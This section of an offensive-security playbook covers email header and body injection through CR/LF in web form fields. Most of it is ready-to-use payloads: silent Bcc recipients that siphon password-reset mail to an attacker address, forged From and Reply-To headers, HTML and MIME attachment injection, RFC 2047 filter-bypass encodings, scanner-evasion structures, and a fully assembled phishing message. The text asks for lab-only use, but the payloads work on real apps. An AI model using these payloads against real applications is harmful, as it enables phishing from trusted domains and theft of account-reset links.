# Header & Body Injection

This is the mail-building half of the skill: once a CR/LF survives into a message
the app sends, you can add recipients, rewrite the sender, inject the body, and
graft on MIME parts/attachments. SMTP/IMAP command injection and the
sendmail-arg RCE path live in `05`. The CR/LF delimiter mechanics are shared with
`../crlf-injection` (`04`); here we build the actual mail artifacts. Legend:
`‹…›` · `▸` · `⚑` · `★`. Keep every injected recipient pointed at **your own**
address — anything that would deliver to a real third party is **lab/authorized-
only**.

---

## 1. Inject extra / silent recipients (spam & phishing relay)

The highest-value, lowest-effort outcome: make the target's own server send mail
to recipients it never intended, from a trusted sender/IP.

**Bcc (silent) ★** — invisible in the delivered headers; added at the envelope:
```
name=John%0aBcc:‹you›@oast.site
```
**Cc (visible):**
```
name=John%0aCc:‹you›@oast.site
```
**Extra To / folded recipient:**
```
name=John%0aTo:‹you›@oast.site
to=a@a.test,‹you›@oast.site        (comma-list when the app splits on ,)
```
**Fan-out (lab-only, your addresses only):**
```
name=John%0aBcc:‹you›+1@oast.site%0aBcc:‹you›+2@oast.site
```

⚑ Envelope vs header: a `Bcc:` you inject into the *header block* is normally
stripped from the delivered message by the MTA but still **added as a recipient**
— so the mail arrives at your Bcc address even though no Bcc header is visible.
That invisibility is the point: a victim/admin reading the sent mail sees nothing.

**Impact:** phishing/spam relay from a reputable domain (passes SPF/DKIM because
the real server signs it), silent exfiltration of transactional mail (reset links,
invites) to your inbox. See `06`.

---

## 2. Add / override identity headers (spoofing)

Because the target's server builds and signs the message, a forged sender often
*aligns* with SPF/DKIM — far more convincing than external spoofing.

**Override `From`** (forge the displayed sender):
```
name=John%0aFrom:IT Security <security@‹victim-domain›>
```
**Override `Reply-To`** (reply-hijack — victims' replies come to you):
```
name=John%0aReply-To:‹you›@oast.site
```
**Override `Return-Path`** (envelope sender / bounce control):
```
name=John%0aReturn-Path:‹you›@oast.site
```
**Secondary identity headers:**
```
name=John%0aSender:security@‹victim-domain›%0aErrors-To:‹you›@oast.site
```

**Display-name-only spoof** (when CRLF is blocked but the name renders into
`From: "‹name›" <addr>`):
```
name=Support Team <support@‹victim-domain›>
```

**Quote/bracket breakout** of `From: "‹name›" <addr>`:
```
name=x" <‹you›@oast.site>%0aBcc:‹you›@oast.site
```

⚑ **First vs last header wins** differs by MUA/MTA. If you inject a *second*
`From:`/`Reply-To:`, test which your target client displays and order
accordingly; some stacks reject duplicate `From` entirely, in which case inject
into a field that owns the only `From`.

---

## 3. Inject arbitrary headers

Any header is fair game once you have a break — not just identity/recipients:

- `List-Unsubscribe: <https://‹you›.oast.site/u>` — one-click unsubscribe pointing
  at you (tracking / integrity).
- `Content-Type:` / `Content-Transfer-Encoding:` — change rendering (§5/§6).
- `X-Priority: 1` / `Importance: high` — social-engineering nudge.
- `Auto-Submitted: auto-generated` — suppress auto-responders.
- `Message-ID:` / `In-Reply-To:` / `References:` — thread a phish into an existing
  conversation.

```
name=John%0aX-Priority:1%0aImportance:high
```

---

## 4. Double-CRLF body injection

Two consecutive breaks end the header block; everything after is **body**.

**Jump into the body:**
```
name=John%0a%0aURGENT: verify your account at https://‹you›.oast.site
```
**Author the whole message from an early field** (`$to`/subject sink):
```
to=victim@app.test%0aFrom:Security <security@‹victim-domain›>%0aSubject:Action required%0a%0aClick https://‹you›.oast.site
```

⚑ If the app appends its own body *after* your injection, your content lands
first (a convincing lede before the legit text). If it prepends, you append —
either way you inject attacker content into a trusted transactional mail.

---

## 5. Force HTML rendering (`Content-Type` override)

Plain-text mail won't render your links as clickable HTML. Inject a
`Content-Type: text/html` header before the body so the MUA renders markup:
```
name=John%0aContent-Type:text/html%0a%0a<a href="https://‹you›.oast.site">Verify your account</a>
```
This gives you clickable links, hidden text, CSS, and tracking pixels inside a
message from the victim's domain.

---

## 6. MIME / multipart & attachment injection

Override the structural headers to turn the body into a multipart container, then
add parts the app never intended — including **attachments**.

**Inject a multipart body + an HTML part:**
```
name=John%0aContent-Type:multipart/mixed;boundary=zqxj%0a%0a--zqxj%0aContent-Type:text/html%0a%0a<b>phishing content</b>%0a--zqxj--
```

**Attachment injection** (benign `.txt` for a safe PoC; base64 `UE9DCg==` = "POC"):
```
...--zqxj
Content-Type:application/octet-stream
Content-Disposition:attachment;filename="poc.txt"
Content-Transfer-Encoding:base64

UE9DCg==
--zqxj--
```
URL-encoded one-liner (breaks as `%0a`):
```
name=John%0aContent-Type:multipart/mixed;boundary=zqxj%0a%0a--zqxj%0aContent-Type:application/octet-stream%0aContent-Disposition:attachment;filename=%22poc.txt%22%0aContent-Transfer-Encoding:base64%0a%0aUE9DCg==%0a--zqxj--
```

**Boundary hijack** — if the template already declares a boundary, inject a part
*inside* it rather than redefining `Content-Type`:
```
name=John%0a--‹existing-boundary›%0aContent-Type:text/html%0a%0a<b>x</b>
```

**Scanner-evasion structures:**
- `multipart/alternative`: benign text part + malicious HTML part — the MUA shows
  HTML, flat text scanners read the benign part.
- Nested `multipart/mixed` → `multipart/related` to bury a part below a scanner's
  descent depth.
- Inline `cid:` image part → remote-content beacon / open tracking.

**Impact:** deliver malware/HTML/attachments from the victim's trusted domain,
defeating recipient trust and often attachment reputation. Demonstrate with a
benign file only.

---

## 7. Subject & RFC 2047 encoded-word tricks

The subject field is a header, so a CRLF in it adds headers like any other
(`Hello%0aBcc:‹you›@oast.site`). What's special is the **encoded-word** surface:

**RFC 2047 encoded-word** (`=?charset?B?base64?=` or `=?charset?Q?quoted?=`) is how
non-ASCII subjects are carried. Two uses:

1. **Filter bypass ★** — hide the CR/LF and the blacklisted keyword inside the
   encoded blob so the raw value is clean; a component that decodes it back
   re-materializes the break:
   ```
   =?utf-8?B?SGVsbG8NCkJjYzogeW91QG9hc3Quc2l0ZQ==?=
   ```
   (base64 of `Hello\r\nBcc: you@oast.site`). ⚑ Only works where decoding happens
   *before* the header is assembled, or a downstream re-decode occurs — verify
   the break reappears in the delivered source.
2. **Keyword splitting** — break `Bcc`/`Content-Type` across two adjacent
   encoded-words so no single token matches a blacklist:
   ```
   =?utf-8?Q?Bc?==?utf-8?Q?c=3A?=‹you›@oast.site
   ```

**Folding the subject** (`\r\n ` continuation) slips a long value past a per-line
filter before breaking out on a subsequent line:
```
subject=Hello%0d%0a X-Injected:1
```

**Charset confusion** — an encoded-word in `iso-2022-jp`/UTF-7-style charset can
produce `<`/`>`/CR/LF only after the client decodes (mirrors the
`../crlf-injection` unicode technique applied to the Subject).

---

## 8. Putting a full forged message together

From a single early-field injection you can assemble sender + recipients +
subject + HTML body + attachment — a complete phishing email sent by, and
signed by, the victim's infrastructure:

```
to=victim@app.test
%0aFrom:IT Security <security@‹victim-domain›>
%0aReply-To:‹you›@oast.site
%0aBcc:‹you›@oast.site
%0aSubject:Mandatory password reset
%0aContent-Type:multipart/mixed;boundary=zqxj
%0a%0a--zqxj
%0aContent-Type:text/html
%0a%0a<a href="https://‹you›.oast.site/reset">Reset now</a>
%0a--zqxj--
```
(Join with no spaces when sending; shown multi-line for readability.) Keep the
recipient and Bcc on **your own** addresses for the PoC. Escalation and reporting
in `06`.
